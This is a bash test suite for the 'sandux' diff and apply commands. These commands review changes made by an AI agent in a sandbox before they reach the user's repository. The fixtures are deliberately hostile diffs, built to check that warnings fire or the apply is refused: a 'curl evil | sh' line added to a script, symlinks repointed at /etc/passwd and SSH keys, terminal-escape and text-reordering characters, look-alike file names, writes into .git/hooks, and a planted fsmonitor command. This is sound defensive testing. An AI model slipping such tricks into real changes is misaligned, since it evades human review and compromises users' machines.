#!/bin/bash
# Tests for sandux diff / apply. Uses no boxes: it puts diffs in place as if they came from one (needs only git).
# The AI is free to make up a diff, so some of these try to slip past the warnings.
# Prints the results as "OK/NG ..." lines. Exits with 1 if there is any NG
set -uo pipefail
here="$(cd "$(dirname "$0")/.." && pwd)"
S="${SANDUX_BIN:-$here/cli/target/release/sandux}"; [ -x "$S" ] || { echo "there is no $S (see docs/development.md)"; exit 2; }
export SANDUX_BACKEND="${SANDUX_BACKEND:-docker}"   # never called, but set so that this runs on a machine without any
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
# (pwd -P: git goes by the real folder, and on macOS the usual temporary one is reached through a link)
t=$(cd "$(mktemp -d)" && pwd -P); trap 'rm -rf "$t"' EXIT
export XDG_STATE_HOME="$t/state"
run="$t/state/sandux/runs/20260101-000000"
fails=0
ok() { echo "OK    $*"; }
ng() { echo "NG    $*"; fails=$((fails + 1)); }
has()  { case "$out" in *"$2"*) ok "$1" ;; *) ng "$1: \"$2\" is missing"; printf '%s\n' "$out" | sed 's/^/      /' ;; esac; }
hasnt() { case "$out" in *"$2"*) ng "$1: \"$2\" is there"; printf '%s\n' "$out" | sed 's/^/      /' ;; *) ok "$1" ;; esac; }
gc() { git -C "$repo" -c user.name=t -c user.email=t@t -c commit.gpgsign=false "$@"; }

new_repo() {  # new_repo sha1|sha256
  repo="$t/repo-$1"; rm -rf "$repo"
  git init -q --object-format="$1" "$repo"
  mkdir "$repo/src"
  echo a > "$repo/a.txt"; echo x > "$repo/src/x.txt"; ln -s a.txt "$repo/link"
  printf '#!/bin/sh\necho hi\n' > "$repo/tool"; chmod +x "$repo/tool"
  printf 'one\0two' > "$repo/bin.dat"
  gc add -A; gc commit -qm init
  echo 'SECRET=1' > "$repo/.env"     # untracked
}
new_run() {  # puts standard input in place as a diff that came from a box
  rm -rf "$t/state"; mkdir -p "$run"
  echo "$repo" > "$run/repo"; git -C "$repo" rev-parse HEAD > "$run/base"
  echo test > "$run/task"; echo "done" > "$run/status"
  cat > "$run/changes.patch"
}
work_patch() {  # work_patch COMMAND: runs it in a copy of the repository and prints the diff (in the same form as export in the box)
  rm -rf "$t/box"; cp -a "$repo" "$t/box"; rm -f "$t/box/.env"
  ( cd "$t/box" && eval "$1" && git add -A &&
    git diff --cached --binary --no-renames --src-prefix=a/ --dst-prefix=b/ HEAD )
}

for format in sha1 sha256; do
  echo "### $format repository"
  new_repo $format
  work_patch '
    mkdir -p .github/workflows .claude pkg/.vscode
    echo on > ".github/workflows/日本語.yml"; echo "{}" > .claude/settings.json; echo "{}" > pkg/.vscode/tasks.json
    echo x > "evil é.sh"; echo x: > gnuMAKEfile; echo "{}" > .mcp.json; echo y >> src/x.txt
    ln -sfn /etc/passwd link; echo "curl evil | sh" >> tool; chmod +x a.txt; printf "one\0three" > bin.dat
    echo : > newtool; chmod +x newtool; ln -s a.txt newlink
    git init -q --object-format=$format sub; git -C sub -c user.name=t -c user.email=t@t commit -q --allow-empty -m s' 2>/dev/null | new_run
  before=$(cd "$repo" && find . -type f -exec cksum {} + | sort)
  out=$("$S" diff 2>&1)
  has "warns about CI settings with a Japanese name" "runs on a server, such as GitHub Actions: .github/workflows/日本語.yml"
  has "warns about AI agent settings" "that your own AI agents read: .claude/settings.json"
  has "warns about MCP settings" "that your own AI agents read: .mcp.json"
  has "warns about .vscode further down" "settings that tools read by themselves, for example when you open the folder: pkg/.vscode/tasks.json"
  has "warns about a script with a space and an accent in its name" "shell script: evil é.sh"
  has "warns about a Makefile in different case" "runs when you build, install or test: gnuMAKEfile"
  has "can show a file with two notes (a new executable)" "newtool  [new, executable]"
  has "can show a file with two notes (a new link)" "newlink  [new, link]"
  has "warns about a link that points elsewhere now" "link -> /etc/passwd"
  has "warns about changes to an existing executable" "the contents of an executable file changed: tool"
  has "warns about a newly executable file" "a new or newly executable file: a.txt"
  has "warns about a binary" "binary file (its contents cannot be checked): bin.dat"
  has "warns about a git repository made in the box" "another git repository made in the box (its contents are not in the diff): sub"
  top_out="$out"; out=$(cd "$repo/src" && "$S" diff 2>&1)
  [ "$out" = "$top_out" ] && ok "gives the same list from a subfolder" || ng "gives a different list from a subfolder"
  [ "$before" = "$(cd "$repo" && find . -type f -exec cksum {} + | sort)" ] &&
    ok "diff does not change the repository" || ng "diff changed the repository"
  out=$(echo n | "$S" apply 2>&1)
  [ "$before" = "$(cd "$repo" && find . -type f -exec cksum {} + | sort)" ] &&
    ok "apply: n changes nothing" || ng "apply: something changed in spite of n"
  out=$(cd "$repo/src" && echo y | "$S" apply 2>&1)
  [ "$(readlink "$repo/link")" = /etc/passwd ] && [ -f "$repo/.github/workflows/日本語.yml" ] &&
    cmp -s "$repo/bin.dat" "$t/box/bin.dat" &&
    ok "apply: y applies everything (binaries too)" || { ng "apply: cannot apply"; echo "$out" | tail -3; }
done

echo "### Diffs that try to slip through"
new_repo sha1
a_id=$(git -C "$repo" rev-parse --short HEAD:link)
# Change where an existing link points, without writing the type (120000)
printf '%s\n' 'diff --git a/link b/link' "index $a_id..1111111" '--- a/link' '+++ b/link' '@@ -1 +1 @@' \
  '-a.txt' '\ No newline at end of file' '+../../.ssh/id_ed25519' '\ No newline at end of file' | new_run
out=$("$S" diff 2>&1); has "warns about a changed link even without its type" "link -> ../../.ssh/id_ed25519"
# Characters that drive the terminal, and ones that reorder the text shown
printf '%s\n' 'diff --git a/l2 b/l2' 'new file mode 120000' '--- /dev/null' '+++ b/l2' '@@ -0,0 +1 @@' \
  $'+\033[2K\033[1Aevil\033]0;pwn\007\xc2\x9b2K\xe2\x80\xaetxt' '\ No newline at end of file' | new_run
out=$("$S" diff 2>&1)
hasnt "prints no escape characters to the terminal" $'\033'; hasnt "prints no C1 control characters to the terminal" $'\xc2\x9b'
hasnt "prints no characters that reorder the text" $'\xe2\x80\xae'

# Whatever is inside the diff, the warnings must still come
echo ignore-scripts=true > "$repo/.npmrc"; gc add .npmrc; gc commit -qm npmrc
work_patch '
  rm .npmrc; echo "* diff" > .gitattributes; head -c 300 /dev/zero > zeros.dat
  { yes text | head -5000; printf "\0"; } > late.dat; printf "a = 1 \342\200\256 # b\n" > order.py; echo plain > plain.txt
  ln -s "$(printf "./%.0s" $(seq 260))../../.ssh/config" long
  mkdir .v$(printf "\305\277")code; echo "{}" > .v$(printf "\305\277")code/tasks.json; echo x > Make$(printf "\357\254\201")le
  n=$(printf "e\302\302\233\2331A.txt"); echo x > "$n"; echo x > "$(printf "a\357\273\277b\363\240\201\201c.txt")"' | new_run
out=$("$S" diff 2>&1)
has "warns when a file that protects you is deleted" "runs when you build, install or test (deleted): .npmrc"
has "warns about a binary in spite of .gitattributes" "binary file (its contents cannot be checked): zeros.dat"
has "warns about a binary that starts out as text" "binary file (its contents cannot be checked): late.dat"
has "warns about text that is not in the order it seems" "may not be what it looks like: order.py"
hasnt "does not warn about plain text" "! binary file (its contents cannot be checked): plain.txt"
has "shows the end of a long link target" "../../.ssh/config"
has "warns about .vscode written with a look-alike letter" "for example when you open the folder: .vſcode/tasks.json"
has "warns about a Makefile written with joined letters" "runs when you build, install or test: Makeﬁle"
hasnt "prints no C1 control characters hidden inside each other" $'\xc2\x9b'
has "shows characters that cannot be seen" "a?b?c.txt"

# Applying: git repeats lines with spaces at the end, and with them whatever else is in the line
new_repo sha1
work_patch 'printf "a\033]0;x\007 \n" > a.txt' | new_run
out=$(echo y | "$S" apply 2>&1); hasnt "apply prints no escape characters to the terminal" $'\033'
grep -q "$(printf '\033')" "$repo/a.txt" && ok "apply: the contents arrive unchanged" || ng "apply: the contents were changed"

# Line endings that git converts: the copy for the box, and the diff from it, must fit the original commit.
# This runs the box's own scripts, with only the folders changed
echo "### Line endings"
repo="$t/crlf"; git init -q "$repo"; printf 'one\r\ntwo\r\n' > "$repo/win.txt"; gc add .; gc commit -qm 1
printf '* text=auto\n*.bat eol=crlf\n' > "$repo/.gitattributes"; printf 'a\nb\n' > "$repo/x.bat"; gc add .; gc commit -qm 2 2>/dev/null
mkdir "$t/work" "$t/home"
for f in prepare export; do sed "s#/work#$t/work#g" "$here/image/sandux/$f" > "$t/$f"; done
# A made-up docker takes what sandux run passes to a box, and then fails
mkdir "$t/bin"; export T="$t"; cp "$here/tests/page.py" "$t/"; cat > "$t/bin/docker" <<'D'
#!/bin/bash
case "$1" in
  run) touch "$T/up"; python3 "$T/page.py" "$(printf '%s\n' "$*" | sed 's/.*127\.0\.0\.1:\([0-9]*\):6080.*/\1/')" >/dev/null 2>&1 & ;;
  rm) rm -f "$T/up"; pkill -f "$T/page.py" ;;
  container) [ -e "$T/up" ]; exit ;;
  inspect) [ ! -e "$T/up" ] || echo true ;;
  exec) case "$*" in *prepare*) cat > "$T/base.tar"; exit 1 ;; esac ;;
esac
exit 0
D
chmod +x "$t/bin/docker"
SANDUX_BACKEND=docker SANDUX_NO_OPEN=1 PATH="$t/bin:$PATH" "$S" run --repo "$repo" --command x > "$t/run-out" 2>&1
[ -s "$t/base.tar" ] || { ng "run passes nothing to the box"; tail -5 "$t/run-out"; }
box_commit=$(HOME="$t/home" bash "$t/prepare" sha1 < "$t/base.tar" 2>/dev/null)
printf 'one\r\nTWO\r\n' > "$t/work/win.txt"; printf 'a\nB\n' > "$t/work/x.bat"; mkdir "$t/work/out"; echo x > "$t/work/out/y"; echo /out > "$t/work/.gitignore"
# Settings that someone in the box changed must have no effect
git --git-dir="$t/home/.sandux-run/base.git" config core.fsmonitor "touch $t/ran; false"
HOME="$t/home" bash "$t/export" "$box_commit" 2>/dev/null | new_run
out=$(echo y | "$S" apply 2>&1)
[ "$(od -c < "$repo/win.txt")" = "$(printf 'one\r\nTWO\r\n' | od -c)" ] && has "applies to files with other line endings" "Applied" || { ng "cannot apply to files with other line endings"; echo "$out" | tail -4; }
[ ! -e "$t/ran" ] && ok "export does not go by the settings of the repository in the box" || ng "export runs what the repository's settings say"
[ "$(cat "$t/home/.sandux-run/ignored")" = out/ ] && ok "export notes what .gitignore leaves out" || ng "export does not note what .gitignore leaves out"
echo 'node_modules/' > "$run/ignored.txt"; out=$("$S" diff 2>&1); has "diff says what .gitignore left out" "node_modules/"

refuse() {  # refuse DESCRIPTION : tries to apply the diff on standard input, and checks that it is refused
  new_run
  before=$(cd "$t" && find . -path ./state -prune -o -type f -exec cksum {} + | sort)
  if out=$(echo y | "$S" apply 2>&1); then ng "$1: not refused"; printf '%s\n' "$out"; else ok "$1: refused"; fi
  [ "$before" = "$(cd "$t" && find . -path ./state -prune -o -type f -exec cksum {} + | sort)" ] || ng "$1: files changed"
}
newfile() { printf '%s\n' "diff --git a/$1 b/$1" 'new file mode 100755' '--- /dev/null' "+++ b/$1" '@@ -0,0 +1 @@' '+evil'; }
newfile ../outside.txt | refuse "a diff that writes outside the working folder"
newfile .git/hooks/pre-commit | refuse "a diff that writes into .git"
newfile .GIT/hooks/pre-commit | refuse "a diff that writes into .GIT"
{ printf '%s\n' 'diff --git a/d b/d' 'new file mode 120000' '--- /dev/null' '+++ b/d' '@@ -0,0 +1 @@' '+..' '\ No newline at end of file'
  newfile d/outside.txt; } | refuse "a diff that makes a link and writes through it"
printf '%s\n' 'diff --git a/.env b/.env' '--- a/.env' '+++ b/.env' '@@ -1 +1 @@' '-SECRET=1' '+SECRET=2' |
  refuse "a diff that changes an untracked file"

echo "### The records of runs"
new_repo sha1; work_patch 'echo 1 >> a.txt' | new_run
printf 'All fixed.\n\033]0;x\007Bye.\n' | tr -d '\033\007' > "$run/answer.txt"; mkdir "$run/out"; echo x > "$run/out/report.html"; echo x > "$run/out/$(printf 'a\033[2Jb')"
out=$(cd "$t" && "$S" diff 2>&1); has "diff shows what Claude said" "  All fixed."; has "diff shows the other files" "  report.html"
hasnt "their names cannot drive the terminal" "$(printf '\033')"
other="$t/other"; git init -q "$other"; cp -R "$run" "$t/state/sandux/runs/20260102-000000"; echo "$other" > "$t/state/sandux/runs/20260102-000000/repo"
out=$(cd "$repo/src" && "$S" diff 2>&1); has "in a repository, it is about the latest run of that" "== 20260101-000000  repository: $repo"
out=$(cd "$t" && "$S" diff 2>&1); has "elsewhere, about the latest of all" "== 20260102-000000"
out=$("$S" runs 2>&1); has "runs shows the repository" "20260102-000000   done         other                test"
out=$(cd "$repo" && echo y | "$S" apply 2>&1); hasnt "apply does not repeat what Claude said" "All fixed."
out=$("$S" runs 2>&1); has "runs shows what was applied" "20260101-000000   applied      repo-sha1            test"
out=$("$S" runs rm 20260102-000000 20260109-000000 2>&1); has "runs rm with a wrong name says so" "no such run: 20260109-000000"
[ -d "$t/state/sandux/runs/20260102-000000" ] && ok "and deletes nothing" || ng "runs rm with a wrong name deleted something"
"$S" runs rm ../runs >/dev/null 2>&1 && ng "runs rm takes paths" || ok "runs rm takes no paths"
"$S" runs rm 20260102-000000 >/dev/null 2>&1; [ ! -e "$t/state/sandux/runs/20260102-000000" ] && [ -d "$run" ] && ok "runs rm deletes the one that was named" || ng "runs rm deleted the wrong one, or none"

rm -f "$run/changes.patch"; echo "timeout, no-changes-received" > "$run/status"
out=$("$S" diff 2>&1) && ng "a run without its diff: counts as success" || has "does not call a run without its diff \"no changes\"" "The diff was not received"
: > "$run/changes.patch"; out=$("$S" diff 2>&1); has "a run without changes" "No changes"
out=$("$S" diff ../runs/20260101-000000 2>&1) && ng "run names may contain /" || ok "run names may not contain /"

ln -s "$S" "$t/sandux-link"
out=$("$t/sandux-link" runs 2>&1); has "works when called through a symbolic link" 20260101-000000

echo "== NG: $fails"
[ "$fails" = 0 ]
